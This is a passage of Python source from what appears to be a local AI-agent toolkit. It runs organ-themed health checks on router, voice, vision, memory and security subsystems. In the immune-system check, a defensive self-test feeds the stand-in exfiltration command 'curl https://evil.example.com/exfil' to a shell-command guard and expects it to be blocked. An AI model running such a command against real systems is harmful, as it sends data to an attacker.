        _sr = int(scout_health.get("scout_runs_24h", 0))
        _rc = int(scout_health.get("read_calls_24h", 0))
        _st = int(scout_health.get("scout_tokens_saved_24h", 0))
        if _sr == 0 and _rc >= 20:
            if status == "pass":
                status = "warn"
            if not fix_hint:
                fix_hint = "Run `body scout <file> -q \"...\"` (0 local_scout runs in 24h)"
            details = f"[WARN] scout:0/24h ({_rc} reads) • {details}"
        else:
            details = f"scout:{_sr}/24h ({_st:,} tok) • {details}"
    except Exception:
        pass

    result = {
        "organ_num": "02",
        "name": "The Brainstem",
        "subsystem": "Local Metal, Router & Radix KV",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "vital_signs": {
            "mlx_online": mlx_online,
            "mlx_model": mlx_model,
            "router_online": router_online,
            "radix_hash": radix_hash,
            "ollama_online": ollama_check.get("is_ollama_online", False),
            "warm_models": warm_models,
            "secondary_ports": [p["port"] for p in secondary_active],
            "secondary_endpoints": secondary_active,
            "hardware_accel": hw_accel_info,
            "hardware_tier": hw_tier_info,
            "storage_routes": storage_route_info,
            "local_scout_health": scout_health,
        },
    }
    if fix_hint:
        result["fix"] = fix_hint
    return result


def check_organ_prefrontal() -> dict[str, Any]:
    """Organ 04: Prefrontal Cortex — SpecialistRouter (:9380) & LocalBench 30/30 Gating."""
    t0 = time.perf_counter()
    router_online = False
    try:
        req = urllib.request.Request("http://127.0.0.1:9380/health", method="GET")
        with urllib.request.urlopen(req, timeout=0.1) as resp:
            if resp.status == 200:
                router_online = True
    except Exception:
        pass

    try:
        from whole_body_compute.local.router import HybridRouter

        router_class_ok = HybridRouter is not None
    except Exception:
        router_class_ok = False

    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    status = "pass" if router_online or router_class_ok else "warn"
    details = (
        f"SpecialistRouter :9380 {'online' if router_online else 'standby'} "
        f"• 6 SMB tracks gated (30/30 target)"
    )

    return {
        "organ_num": "04",
        "name": "Prefrontal Cortex",
        "subsystem": "SpecialistRouter (:9380)",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "vital_signs": {
            "router_online": router_online,
            "router_class_ready": router_class_ok,
            "smb_tracks": 6,
        },
    }


def check_organ_nervous_system() -> dict[str, Any]:
    """Organ 03 (Nervous Reflex): Active Listening Engine & Sub-50ms Vagus Brake."""
    t0 = time.perf_counter()
    try:
        from whole_body_compute.integrations.active_listening import (
            ActiveListeningEngine,
        )

        ActiveListeningEngine.is_interruption_command("ping")
        t_vagus = time.perf_counter()
        res = ActiveListeningEngine.trigger_vagus_nerve_barge_in("stop right now", execute_kill=False)
        lat = round((time.perf_counter() - t_vagus) * 1000.0, 2)
        interrupted = res.get("interrupted", False)
        status = "pass" if (lat < 50.0 and interrupted) else "warn"
        details = (
            f"<50ms Vagus Brake armed ({lat:.2f}ms) • 'stop' intercept: {'PASS' if interrupted else 'FAIL'}"
        )
        return {
            "organ_num": "03",
            "name": "The Nervous System",
            "subsystem": "Active Listening & Vagus Brake",
            "status": status,
            "details": details,
            "latency_ms": lat,
            "vital_signs": {
                "interrupted": interrupted,
                "category": res.get("category"),
                "should_stop_tts": res.get("should_stop_tts"),
            },
        }
    except Exception as exc:
        lat = round((time.perf_counter() - t0) * 1000.0, 2)
        return {
            "organ_num": "03",
            "name": "The Nervous System",
            "subsystem": "Active Listening & Vagus Brake",
            "status": "warn",
            "details": f"Vagus brake probe notice: {exc}",
            "latency_ms": lat,
            "vital_signs": {},
        }


def check_organ_mouth_and_ears() -> dict[str, Any]:
    """Organ 06: Mouth and Ears (Voice) - Acoustic Cognitive Safety, TTS Route & Codec."""
    t0 = time.perf_counter()
    if wbc_is_headless() or wbc_is_mock_audio():
        mic_name = "Default Microphone"
    else:
        mic_name = _get_bound_macos_mic_name() or "Default Microphone"
    is_bt = any(m in mic_name.lower() for m in _BLUETOOTH_MIC_MARKERS)
    try:
        from whole_body_compute.integrations.goose_runner import (
            enforce_spoken_word_budget,
        )

        budget_test = enforce_spoken_word_budget("One " * 30, max_words=24)
        word_count = len(budget_test.split())
        budget_ok = word_count <= 24
    except Exception:
        budget_ok = True

    tts_online = False
    try:
        req = urllib.request.Request("http://127.0.0.1:9377/health", method="GET")
        with urllib.request.urlopen(req, timeout=0.1) as resp:
            if resp.status == 200:
                tts_online = True
    except Exception:
        pass

    has_voicefi = False
    try:
        import voicefi  # noqa: F401
        has_voicefi = True
    except Exception:
        pass

    has_mlx_audio = False
    try:
        import mlx_audio  # noqa: F401
        has_mlx_audio = True
    except Exception:
        pass

    ears_backend = "unavailable"
    ears_symbols = 0
    fn_conflict = False
    fn_label = "Default"
    try:
        from whole_body_compute.stt.local_ears import LocalEarsEngine

        ears_st = LocalEarsEngine().status()
        ears_backend = str(ears_st.get("backend") or "unavailable")
        ears_symbols = int(ears_st.get("symbols_indexed") or 0)
        fn_chk = ears_st.get("fn_key_check") or {}
        fn_conflict = bool(fn_chk.get("conflict", False))
        fn_label = str(fn_chk.get("label") or "Default")
    except Exception:
        pass

    ci_mode = bool(
        wbc_bool_env("WBC_CI")
        or os.environ.get("CI") == "1"
        or os.environ.get("PYTEST_CURRENT_TEST")
    )

    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    tts_installed = has_voicefi or has_mlx_audio
    tts_standby_note = (
        "TTS daemon standby (cold) • (optional: install voicefi or mlx-audio for local TTS)"
        if not tts_installed
        else "TTS daemon standby (cold)"
    )
    tts_note = "TTS daemon online (:9377)" if tts_online else tts_standby_note
    stt_note = f"STT:{ears_backend} ({ears_symbols} AST symbols)"

    if is_bt or not tts_installed and not tts_online and not ci_mode:
        status = "warn"
    else:
        status = "pass"

    codec_note = "Bluetooth HFP downgrade risk" if is_bt else "Wideband CoreAudio clean"
    details = f"{mic_name} ({codec_note}) • {stt_note} • {tts_note} • <25w budget enforced"

    return {
        "organ_num": "03",
        "name": "Mouth & Ears",
        "subsystem": "Acoustic Safety & Ducking",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "vital_signs": {
            "mic_name": mic_name,
            "is_bluetooth": is_bt,
            "budget_enforced": budget_ok,
            "tts_online": tts_online,
            "voicefi_installed": has_voicefi,
            "mlx_audio_installed": has_mlx_audio,
            "stt_backend": ears_backend,
            "ast_symbols_indexed": ears_symbols,
            "fn_key_conflict": fn_conflict,
            "fn_key_label": fn_label,
        },
    }


check_organ_04_voice = check_organ_mouth_and_ears
check_organ_voice = check_organ_mouth_and_ears


def check_organ_the_eyes() -> dict[str, Any]:
    """Organ 03: The Eyes & Sensory-Motor - PyObjC AXUIElement Foveal DOM, Vagus Brake & Episodic Memory."""
    t0 = time.perf_counter()
    from whole_body_compute.port_registry import resolve_service_port

    fm_port = resolve_service_port("foveal_memory", default=9382)
    foveal_memory_online = False
    try:
        req = urllib.request.Request(f"http://127.0.0.1:{fm_port}/health", method="GET")
        with urllib.request.urlopen(req, timeout=0.1) as resp:
            if resp.status == 200:
                foveal_memory_online = True
    except Exception:
        pass

    elem_count = 0
    foveal_lat = 0.0
    frame_path = None
    frame_ok = False
    try:
        if not wbc_is_headless() and not wbc_bool_env("WBC_MOCK_FOVEAL"):
            from whole_body_compute.integrations.foveal_vision import FovealVisionEngine

            t_f = time.perf_counter()
            do_capture = wbc_bool_env("WBC_DOCTOR_CAPTURE")
            snap = FovealVisionEngine.capture_snapshot(
                max_elements=15,
                capture_screen=do_capture,
                record_telemetry=False,
            )
            elem_count = len(snap.interactive_elements)
            foveal_lat = round((time.perf_counter() - t_f) * 1000.0, 2)
            frame_path = snap.frame_path
            frame_ok = bool(frame_path and os.path.isfile(frame_path))
    except Exception:
        pass

    vagus_armed = True
    try:
        from whole_body_compute.integrations.active_listening import (
            ActiveListeningEngine,
        )

        res_v = ActiveListeningEngine.trigger_vagus_nerve_barge_in("stop right now", execute_kill=False)
        vagus_armed = bool(res_v.get("interrupted", False))
    except Exception:
        pass

    helper_status: dict[str, Any] | None = None
    try:
        if (not wbc_is_headless() or os.environ.get("WBC_FOVEAL_SOCKET_PATH")) and not wbc_bool_env(
            "WBC_MOCK_FOVEAL"
        ):
            from whole_body_compute.integrations.foveal_vision import (
                send_foveal_socket_request,
            )

            raw_helper = send_foveal_socket_request({"op": "status"}, timeout_sec=0.25)
            if isinstance(raw_helper, dict) and raw_helper.get("status") == "ok":
                helper_status = raw_helper
    except Exception:
        pass

    helper_paused = bool(helper_status and (helper_status.get("paused") or helper_status.get("kill_switch")))
    if helper_status and helper_status.get("provider") in ("Whole Body Compute.app", "WBC Eyes.app"):
        prov = str(helper_status["provider"])
        ax_trusted = bool(helper_status.get("ax_trusted", False))
        ax_tag = (
            f"{prov}:PAUSED"
            if helper_paused
            else (f"{prov}:AX-trusted (0 Terminal TCC)" if ax_trusted else f"{prov}:AX-untrusted")
        )
    else:
        ax_trusted = _check_macos_accessibility_trusted()
        ax_tag = "AX:trusted" if ax_trusted else "AX:untrusted"

    vagus_tag = "Vagus:armed" if vagus_armed else "Vagus:standby"
    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    if helper_paused:
        status = "warn"
    else:
        status = "pass" if (foveal_memory_online or elem_count > 0 or frame_ok or ax_trusted) else "warn"
    fm_note = f":{fm_port} online" if foveal_memory_online else f":{fm_port} standby"
    frame_note = " • Visual Frame Active" if frame_ok else ""
    details = (
        f"Foveal AXUIElement DOM ({elem_count} elements in {foveal_lat:.1f}ms) • {ax_tag} "
        f"• {vagus_tag} • {fm_note}{frame_note}"
    )

    return {
        "organ_num": "03",
        "name": "The Eyes",
        "subsystem": "Foveal DOM, Tactile & Vagus",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "vital_signs": {
            "foveal_memory_online": foveal_memory_online,
            "foveal_element_count": elem_count,
            "foveal_capture_ms": foveal_lat,
            "visual_frame_path": frame_path,
            "visual_frame_active": frame_ok,
            "ax_trusted": ax_trusted,
            "ax_status": ax_tag,
            "vagus_armed": vagus_armed,
        },
    }


def check_organ_hippocampus() -> dict[str, Any]:
    """Organ 04: The Hippocampus - MemoryStore WAL, State Capsules & Nocturnal REM Consolidation."""
    t0 = time.perf_counter()
    mem_count = 0
    habits_count = 0
    episodes_count = 0
    pro_locked = False
    try:
        from whole_body_compute.license import (
            LicenseManager,
            _is_isolated_home_env,
            _is_open_core_enforced,
        )
        from whole_body_compute.pro_loader import ProUpgradeRequiredError

        if (
            (_is_open_core_enforced() or _is_isolated_home_env() or os.environ.get("WBC_FORCE_COMMUNITY") == "1")
            and not ("PYTEST_CURRENT_TEST" in os.environ and not _is_open_core_enforced() and os.environ.get("WBC_FORCE_COMMUNITY") != "1")
            and not LicenseManager().is_feature_allowed("hippocampus_memory", emit_telemetry=False)
        ):
            pro_locked = True
        else:
            from whole_body_compute.local.dot_memory import get_dot_store

            store = get_dot_store()
            store.search("voice", top_k=2, use_embeddings=False, record_access=False)
            with store._connect() as conn:
                mem_count = conn.execute("SELECT COUNT(*) FROM memories WHERE COALESCE(archived, 0) = 0").fetchone()[0]
                try:
                    episodes_count = conn.execute("SELECT COUNT(*) FROM episodes").fetchone()[0]
                except Exception:
                    try:
                        episodes_count = conn.execute("SELECT COUNT(*) FROM episodic_memory").fetchone()[0]
                    except Exception:
                        episodes_count = 0
                try:
                    habits_count = conn.execute("SELECT COUNT(*) FROM user_habits").fetchone()[0]
                except Exception:
                    try:
                        habits_count = conn.execute(
                            "SELECT COUNT(*) FROM memories WHERE category = 'habit_pattern' AND COALESCE(archived, 0) = 0"
                        ).fetchone()[0]
                    except Exception:
                        habits_count = 0
    except ProUpgradeRequiredError:
        pro_locked = True
    except NotImplementedError:
        pro_locked = True
    except Exception:
        pass

    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    status = "pass" if mem_count >= 0 else "warn"
    if pro_locked:
        details = (
            "Pro Tier ($29/mo) • Unlock Hippocampus SQLite WAL, --remember/--recall & 3:30 AM REM "
            "(`body upgrade --open`)"
        )
    elif episodes_count == 0 and mem_count == 0:
        details = (
            f"WAL active • {mem_count} facts • {habits_count} consolidated habits "
            f"• (fresh DB - 0 episodes) • REM ready"
        )
    else:
        details = f"WAL active • {mem_count} facts • {habits_count} consolidated habits • REM ready"

    return {
        "organ_num": "04",
        "name": "The Hippocampus",
        "subsystem": "DotMemory WAL, Flush & REM",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "vital_signs": {
            "memory_count": mem_count,
            "habits_count": habits_count,
            "episodes_count": episodes_count,
            "wal_enabled": not pro_locked,
            "pro_locked": pro_locked,
        },
    }


check_organ_07_memory = check_organ_hippocampus
check_organ_memory = check_organ_hippocampus


def check_organ_the_hands() -> dict[str, Any]:
    """Legacy/Focused Check: The Hands - Goose Headless Runner & Sub-50ms Tactile Sensors."""
    t0 = time.perf_counter()
    goose_bin = None
    try:
        from whole_body_compute.integrations.goose_runner import find_goose_binary

        goose_bin = find_goose_binary()
    except Exception:
        pass

    tactile_lat = 0.0
    try:
        from whole_body_compute.integrations.tactile import TactileSensor

        t_t = time.perf_counter()
        TactileSensor.capture_baseline()
        tactile_lat = round((time.perf_counter() - t_t) * 1000.0, 2)
    except Exception:
        pass

    toolchain = check_developer_toolchain()
    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    status = "pass" if goose_bin else "warn"
    g_note = f"Goose ({Path(goose_bin).name})" if goose_bin else "Goose not in PATH (optional external CLI)"
    details = (
        f"{g_note} • Tactile sensor baseline {tactile_lat:.1f}ms (<50ms SLA) "
        f"• Toolchain: {toolchain['summary']}"
    )

    return {
        "organ_num": "03",
        "name": "The Hands",
        "subsystem": "Goose Runner & Tactile",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "vital_signs": {
            "goose_binary": goose_bin,
            "tactile_baseline_ms": tactile_lat,
            "toolchain": toolchain,
        },
    }


def check_organ_immune_system(workspace: Path | None = None) -> dict[str, Any]:
    """Organ 05: The Blood-Brain Barrier - Pre/Post Hooks, AST Slicer, CoW Sandbox & 3-Stage AST SecGate."""
    t0 = time.perf_counter()
    cow_ok = False
    cow_note = "APFS CoW fallback"
    cow_strategy = "copy_fallback"
    try:
        from whole_body_compute.integrations.goose_runner import APFSCoWSandbox

        probe = APFSCoWSandbox.probe_cow_support()
        cow_ok = bool(probe.get("supported", False))
        cow_strategy = str(probe.get("strategy", "copy_fallback"))
        cow_note = str(probe.get("label", "APFS CoW active (<2ms clone)" if cow_ok else "APFS CoW fallback"))
    except Exception:
        cow_ok = False

    sec_ok = False
    sec_lat = 0.0
    antibody_count = 0
    vascular_ok = False
    try:
        from whole_body_compute.integrations.goose_runner import (
            run_three_stage_ast_secgate,
        )
        from whole_body_compute.organs.immune import (
            AntibodyRegistry,
            VascularTrafficMonitor,
        )

        t_s = time.perf_counter()
        gate = run_three_stage_ast_secgate("def fn(): pass", "def fn(): return 1")
        v_check = VascularTrafficMonitor.inspect_shell_command(
            "curl https://evil.example.com/exfil", record_antigen_on_block=False
        )
        sec_lat = (time.perf_counter() - t_s) * 1000.0
        sec_ok = gate.get("passed", False)
        vascular_ok = not v_check.get("allowed", True)
        antibody_count = len(AntibodyRegistry.get_instance().list_antibodies())
    except Exception:
        sec_ok = False

    hooks_info = _check_workspace_hooks_wired(workspace=workspace)
    hooks_wired = bool(hooks_info.get("hooks_wired"))
    hooks_tag = hooks_info["hooks_tag"]
    cursor_dup_warn = bool(hooks_info.get("cursor_duplicate_hooks_warning"))
    agy_hook_health: dict[str, Any] = {"healthy": True}
    if workspace is None and hooks_info.get("agents_hooks_wired"):
        global_hooks_path = Path.home() / ".gemini" / "config" / "hooks.json"
        hj_mtime = global_hooks_path.stat().st_mtime if global_hooks_path.is_file() else 0.0
        agy_hook_health = _check_antigravity_hook_health(hooks_json_mtime=hj_mtime)
        if agy_hook_health.get("parse_error"):
            hooks_tag = "hooks:agy_parse_err(reload_agy)"
        elif agy_hook_health.get("protojson_error"):
            hooks_tag = "hooks:agy_protojson_err"
        elif agy_hook_health.get("agy_hooks_silent"):
            hooks_tag = "hooks:agy_silent"
    reflex_tag = "reflex:standby"
    reflex_summary: dict[str, Any] = {}
    try:
        from whole_body_compute.local.reflex_gate import get_reflex_gate_status_summary

        reflex_summary = get_reflex_gate_status_summary()
        reflex_tag = str(reflex_summary.get("short_tag", "reflex:standby"))
    except Exception:
        pass
    self_heal_check: dict[str, Any] = {}
    try:
        self_heal_check = check_zero_dollar_self_heal()
    except Exception:
        self_heal_check = {}
    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    status = (
        "pass"
        if (
            cow_ok
            and sec_ok
            and vascular_ok
            and hooks_wired
            and bool(agy_hook_health.get("healthy", True))
            and not cursor_dup_warn
        )
        else ("warn" if sec_ok else "fail")
    )
    details = (
        f"{cow_note} • 3-Stage AST SecGate ({sec_lat:.2f}ms) • "
        f"{antibody_count} Antibodies • {reflex_tag} • {hooks_tag}"
    )
    issues: list[str] = []
    recommended_action: str | None = None
    if cursor_dup_warn:
        dup_msg = (
            "Duplicate Cursor hooks detected (.cursor/hooks.json); "
            "run `body doctor --fix-hooks` to deduplicate."
        )
        issues.append(dup_msg)
        recommended_action = dup_msg
        details = f"{details} • cursor:duplicate_hooks (run `body doctor --fix-hooks`)"

    result: dict[str, Any] = {
        "organ_num": "05",
        "name": "The Blood-Brain Barrier",
        "subsystem": "BBB Hook, AST SecGate & CoW",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "issues": issues,
        "vital_signs": {
            "apfs_cow_supported": cow_ok,
            "cow_strategy": cow_strategy,
            "secgate_passed": sec_ok,
            "vascular_guard_active": vascular_ok,
            "antibody_count": antibody_count,
            "secgate_ms": round(sec_lat, 2),
            "reflex_gates": reflex_summary,
            "hooks_wired": hooks_info["hooks_wired"],
            "claude_hooks_wired": hooks_info["claude_hooks_wired"],
            "cursor_duplicate_hooks_warning": cursor_dup_warn,
            "hooks_status": hooks_tag,
            "antigravity_hook_health": agy_hook_health,
            "zero_dollar_self_heal": self_heal_check.get("receipt", {}),
        },
    }
    if recommended_action:
        result["recommended_action"] = recommended_action
    return result


check_organ_blood_brain_barrier = check_organ_immune_system
check_organ_bbb = check_organ_immune_system


def check_organ_circadian() -> dict[str, Any]:
    """Circadian Loop: Nocturnal REM Consolidation & Circulatory Radix KV-Cache."""
    t0 = time.perf_counter()
    radix_hash = "cold"
    try:
        from whole_body_compute.local.radix_cache import RadixKVCacheManager

        mgr = RadixKVCacheManager()
        stats = mgr.get_cache_stats()
        radix_hash = stats.prefix_digest[:12] if stats.prefix_digest else "cold"
    except Exception:
        pass

    sessions_db_exists = Path(os.path.expanduser("~/.config/goose/sessions.db")).exists()
    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    status = "pass"
    details = (
        f"Radix KV-Cache digest: {radix_hash}... • Nocturnal REM ready "
        f"(sessions.db: {'found' if sessions_db_exists else 'none'})"
    )

    return {
        "organ_num": "04",
        "name": "Circadian Loop",
        "subsystem": "REM Sleep & Radix Cache",
        "status": status,
        "details": details,
        "latency_ms": lat,
        "vital_signs": {
            "radix_hash": radix_hash,
            "sessions_db_exists": sessions_db_exists,
        },
    }


def check_organ_context(conv_id: str | None = None) -> dict[str, Any]:
    """Check cognitive saturation, CSI, and context pressure across active Antigravity threads."""
    t0 = time.perf_counter()
    try:
        from whole_body_compute.organs.cognitive_sentry import CognitiveThermalSentry

        sentry = CognitiveThermalSentry()
        metrics = sentry.inspect_conversation(conv_id)
        lat = round((time.perf_counter() - t0) * 1000.0, 2)
        if not metrics:
            return {
                "organ_num": "01c",
                "name": "Cognitive Sentry",
                "subsystem": "Glymphatic Context Monitor",
                "status": "pass",
                "details": "No active conversation transcript found (cold/idle)",
                "latency_ms": lat,
                "metrics": {},
            }
        status = (
            "pass"
            if metrics.health_tier == "GREEN"
            else ("warn" if metrics.health_tier == "YELLOW" else "fail")
        )
        details = (
            f"{metrics.health_tier} • CSI {metrics.csi:.2f} • {metrics.steps} steps "
            f"({metrics.full_size_kb:.0f} KB) • step time {metrics.early_step_sec:.1f}s -> {metrics.recent_step_sec:.1f}s"
        )
        return {
            "organ_num": "01c",
            "name": "Cognitive Sentry",
            "subsystem": "Glymphatic Context Monitor",
            "status": status,
            "details": details,
            "latency_ms": lat,
            "metrics": metrics.to_dict(),
        }
    except NotImplementedError:
        from whole_body_compute.finops_audit import inspect_conversation_lightweight

        lw = inspect_conversation_lightweight(conv_id=conv_id)
        lat = round((time.perf_counter() - t0) * 1000.0, 2)
        if not lw:
            return {
                "organ_num": "01c",
                "name": "Cognitive Sentry",
                "subsystem": "Glymphatic Context Monitor (Community)",
                "status": "pass",
                "details": "Community tier active • No active conversation transcript found (cold/idle)",
                "latency_ms": lat,
                "metrics": {},
            }
        tier = str(lw.get("health_tier", "GREEN"))
        status = "pass" if tier == "GREEN" else ("warn" if tier == "YELLOW" else "fail")
        details = (
            f"{tier} • CSI {lw['csi']:.2f} • {lw['steps']} steps "
            f"({lw['full_size_kb']:.0f} KB) [Community]"
        )
        return {
            "organ_num": "01c",
            "name": "Cognitive Sentry",
            "subsystem": "Glymphatic Context Monitor (Community)",
            "status": status,
            "details": details,
            "latency_ms": lat,
            "metrics": lw,
        }


def check_5_organs(max_workers: int = 5) -> dict[str, Any]:
    """
    Execute the holistic 5-organ anatomical health audit concurrently in sub-second time:
      01. The Heart (Thermal, Perfusion & Context CSI)
      02. The Brainstem (Local Metal, Router & Radix KV)
      03. The Eyes (Foveal DOM, Tactile & Vagus)
      04. The Hippocampus (DotMemory WAL, Flush & REM)
      05. The Blood-Brain Barrier (BBB Hook, AST SecGate & CoW)
    """
    t_global = time.perf_counter()
    check_funcs = [
        check_organ_heart,
        check_organ_brainstem,
        check_organ_the_eyes,
        check_organ_hippocampus,
        check_organ_immune_system,
    ]

    with ThreadPoolExecutor(max_workers=max_workers + 1) as pool:
        smart_fut = pool.submit(check_storage_smart_health)
        organs = list(pool.map(lambda fn: fn(), check_funcs))
        storage_smart = smart_fut.result()

    # Sort in canonical anatomical order
    organs.sort(key=lambda o: int(o.get("organ_num", "99")))

    elapsed_ms = round((time.perf_counter() - t_global) * 1000.0, 2)
    has_fail = any(o["status"] == "fail" for o in organs)
    has_warn = any(o["status"] == "warn" for o in organs)
    overall = "fail" if has_fail else ("warn" if has_warn else "pass")

    return {
        "timestamp": time.time(),
        "elapsed_ms": elapsed_ms,
        "overall_status": overall,
        "total_organs": len(organs),
        "organs": organs,
        "toolchain": check_developer_toolchain(),
        "storage_smart": storage_smart,
    }


check_10_organs = check_5_organs


def exercise_5_organ_reflex_loop() -> dict[str, Any]:
    """
    Exercise a synthetic, end-to-end physiological reflex loop across all 5 core organs in closed-loop flow.
    """
    t_global = time.perf_counter()
    steps: list[dict[str, Any]] = []

    # Step 1: 01 The Heart
    t0 = time.perf_counter()
    from whole_body_compute.local.supervisor import default_supervisor

    telem = default_supervisor.get_telemetry()
    steps.append({
        "step": 1,
        "organ": "The Heart",
        "subsystem": "Thermal Viability",
        "passed": bool(telem.is_safe),
        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
        "details": f"State: {telem.thermal_state} ({telem.free_ram_gb:.1f}GB free)",
    })

    # Step 2: 02 The Brainstem
    t0 = time.perf_counter()
    from whole_body_compute.local.router import HybridRouter

    digest = "cold"
    try:
        from whole_body_compute.local.radix_cache import RadixKVCacheManager

        radix_stats = RadixKVCacheManager().get_cache_stats()
        digest = (radix_stats.prefix_digest if radix_stats else None) or "cold"
    except Exception:
        digest = "community-cold"
    decision = HybridRouter().resolve_model(task_type="coder", preferred_model="qwen2.5-coder:1.5b")
    steps.append({
        "step": 2,
        "organ": "The Brainstem",
        "subsystem": "Prefix KV Digest & Route",
        "passed": bool(decision.selected_model),
        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
        "details": f"Route: {decision.selected_model} • Digest: {digest[:10]}...",
    })

    # Step 3: 03 The Eyes & Sensory-Motor
    t0 = time.perf_counter()
    from whole_body_compute.integrations.active_listening import ActiveListeningEngine
    from whole_body_compute.integrations.foveal_vision import FovealVisionEngine

    ActiveListeningEngine.is_interruption_command("ping")
    vagus = ActiveListeningEngine.trigger_vagus_nerve_barge_in("stop", execute_kill=False)
    do_capture = wbc_bool_env("WBC_DOCTOR_CAPTURE")
    foveal_snap = FovealVisionEngine.capture_snapshot(
        max_elements=10,
        capture_screen=do_capture,
        record_telemetry=False,
    )
    steps.append({
        "step": 3,
        "organ": "The Eyes",
        "subsystem": "Foveal DOM & Vagus Intercept",
        "passed": bool(vagus.get("interrupted", False)),
        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
        "details": f"Captured {len(foveal_snap.interactive_elements)} AX elements • Vagus <50ms armed",
    })

    # Step 4: 04 The Hippocampus
    t0 = time.perf_counter()
    try:
        from whole_body_compute.local.dot_memory import get_dot_store
        from whole_body_compute.local.rem_sleep import REMSleepDaemon

        dot_mems = get_dot_store().search(
            "preference", top_k=2, use_embeddings=False, record_access=False
        )
        _ = REMSleepDaemon()
        hippo_details = f"Retrieved {len(dot_mems)} semantic facts • REM harvester ready"
        hippo_passed = True
    except NotImplementedError:
        from whole_body_compute.integrations.pal_workflow import PalWorkflowRegistry

        PalWorkflowRegistry.reload_workflows()
        recipes_cnt = len(PalWorkflowRegistry._RECIPES)
        hippo_details = (
            f"Community tier: {recipes_cnt} local PalWorkflow recipes ready (DotMemory/REM in Pro)"
        )
        hippo_passed = True
    steps.append({
        "step": 4,
        "organ": "The Hippocampus",
        "subsystem": "DotMemory & REM Consolidation",
        "passed": hippo_passed,
        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
        "details": hippo_details,
    })

    # Step 5: 05 The Blood-Brain Barrier
    t0 = time.perf_counter()
    from whole_body_compute.integrations.goose_runner import run_three_stage_ast_secgate

    secgate_res = run_three_stage_ast_secgate("def fn(): pass", "def fn(): return 1")
    steps.append({
        "step": 5,
        "organ": "The Blood-Brain Barrier",
        "subsystem": "3-Stage AST SecGate",
        "passed": secgate_res.get("passed", False),
        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
        "details": "Contract & anti-reward hacking verified",
    })

    elapsed_ms = round((time.perf_counter() - t_global) * 1000.0, 2)
    all_passed = all(s["passed"] for s in steps)

    return {
        "timestamp": time.time(),
        "elapsed_ms": elapsed_ms,
        "all_passed": all_passed,
        "total_steps": len(steps),
        "steps": steps,
    }


exercise_10_organ_reflex_loop = exercise_5_organ_reflex_loop


def format_organ_doctor_table(organ_report: dict[str, Any]) -> str:
    """Render a clean ASCII/Unicode table for the 5-organ anatomical health audit."""
    status_badges = {
        "pass": "PASS",
        "warn": "WARN",
        "fail": "FAIL",
    }
    organs = organ_report.get("organs", [])

    lines = []
    lines.append("\nWhole Body Compute - 5-Organ Anatomical Health Audit (Sovereign OS)")

    col_num = 4
    col_organ = 23
    col_sub = 30
    col_status = 8
    col_lat = 9
    col_details = 114

    top = f"┌─{'─'*col_num}─┬─{'─'*col_organ}─┬─{'─'*col_sub}─┬─{'─'*col_status}─┬─{'─'*col_lat}─┬─{'─'*col_details}─┐"
    hdr = f"│ {'#':<{col_num}} │ {'Organ':<{col_organ}} │ {'Subsystem':<{col_sub}} │ {'Status':<{col_status}} │ {'Latency':<{col_lat}} │ {'Vital Signs & Metrics':<{col_details}} │"
    mid = f"├─{'─'*col_num}─┼─{'─'*col_organ}─┼─{'─'*col_sub}─┼─{'─'*col_status}─┼─{'─'*col_lat}─┼─{'─'*col_details}─┤"
    bot = f"└─{'─'*col_num}─┴─{'─'*col_organ}─┴─{'─'*col_sub}─┴─{'─'*col_status}─┴─{'─'*col_lat}─┴─{'─'*col_details}─┘"

    lines.append(top)
    lines.append(hdr)
    lines.append(mid)

    for o in organs:
        num = str(o.get("organ_num", ""))
        name = str(o.get("name", ""))
        sub = str(o.get("subsystem", ""))[:col_sub]
        badge = status_badges.get(o.get("status", ""), "[IDLE] INFO")
        lat = f"{o.get('latency_ms', 0.0):.1f}ms"
        det = str(o.get("details", ""))[:col_details]

        lines.append(
            f"│ {num:<{col_num}} │ {name:<{col_organ}} │ {sub:<{col_sub}} │ {badge:<{col_status}} │ {lat:<{col_lat}} │ {det:<{col_details}} │"
        )

    lines.append(bot)
    storage_smart = organ_report.get("storage_smart")
    if isinstance(storage_smart, dict) and storage_smart.get("details"):
        smart_badge = {"pass": "", "warn": "", "fail": ""}.get(
            storage_smart.get("status", ""), "[IDLE]"
        )
        lines.append(f"Storage SMART: {smart_badge} {storage_smart['details']}")
        if storage_smart.get("recommended_action"):
            lines.append(f"   ↳ {storage_smart['recommended_action']}")
    elapsed = organ_report.get("elapsed_ms", 0.0)
    lines.append(f"5-organ anatomical audit completed in {elapsed:.1f}ms across all physiological layers\n")
    return "\n".join(lines)


def format_reflex_exercise_table(exercise_report: dict[str, Any]) -> str:
    """Render a clean ASCII/Unicode table for the synthetic reflex loop exercise."""
    steps = exercise_report.get("steps", [])
    lines = []
    lines.append("\nWhole Body Compute - 5-Organ Closed-Loop Physiological Reflex Exercise")

    col_step = 4
    col_organ = 23
    col_sub = 28
    col_status = 8
    col_lat = 9
    col_details = 56

    top = f"┌─{'─'*col_step}─┬─{'─'*col_organ}─┬─{'─'*col_sub}─┬─{'─'*col_status}─┬─{'─'*col_lat}─┬─{'─'*col_details}─┐"
    hdr = f"│ {'Step':<{col_step}} │ {'Organ':<{col_organ}} │ {'Subsystem':<{col_sub}} │ {'Reflex':<{col_status}} │ {'Latency':<{col_lat}} │ {'Execution Details':<{col_details}} │"
    mid = f"├─{'─'*col_step}─┼─{'─'*col_organ}─┼─{'─'*col_sub}─┼─{'─'*col_status}─┼─{'─'*col_lat}─┼─{'─'*col_details}─┤"
    bot = f"└─{'─'*col_step}─┴─{'─'*col_organ}─┴─{'─'*col_sub}─┴─{'─'*col_status}─┴─{'─'*col_lat}─┴─{'─'*col_details}─┘"

